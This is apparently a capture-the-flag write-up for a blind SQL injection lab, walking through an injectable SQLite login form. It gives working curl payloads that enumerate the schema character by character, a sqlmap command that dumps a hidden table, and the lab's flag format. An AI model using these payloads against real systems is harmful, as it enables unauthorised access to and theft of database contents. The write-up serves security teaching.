# Writeup: Blind SQLi: The Dark Side

## Attack vector

The login form (`POST /`) concatenates `username` and `password` into its SQL query. SQL errors are
hidden; the only signal is the page returned: `Login successful! Welcome back.` or `Login failed!`.
This is a boolean blind SQL injection. The flag is in a table the application never uses, so the
schema has to be enumerated first.

## Tools

- `curl` or a short script; or `sqlmap`

## Steps

### 1. Confirm the oracle

```bash
curl -s -d "username=nobody' OR 1=1--&password=x" http://TARGET/ | grep -o 'Welcome back'   # true
curl -s -d "username=nobody' OR 1=2--&password=x" http://TARGET/ | grep -o 'Login failed'   # false
```

### 2. Enumerate the schema

Ask yes/no questions about `(SELECT group_concat(name) FROM sqlite_master WHERE type='table')`,
one character at a time:

```bash
curl -s -d "username=nobody' OR unicode(substr((SELECT group_concat(name) FROM sqlite_master WHERE type='table'),1,1))>=100--&password=x" http://TARGET/
```

The tables are `users` and `shadow_messages`. The columns of the second one come from
`pragma_table_info('shadow_messages')`: `id`, `author`, `message`.

### 3. Extract the message

Same technique on `(SELECT message FROM shadow_messages)`. With sqlmap:

```bash
sqlmap -u http://TARGET/ --data "username=a&password=b" -p username --technique=B --dbms=sqlite \
       -T shadow_messages --dump --batch
```

## Flag

The message left by the attacker ends with the flag. It is generated for each lab instance:
`CTF{Bl1nd_Sql_Inj3cti0n_1s_Fun_<16 hex chars>}`.
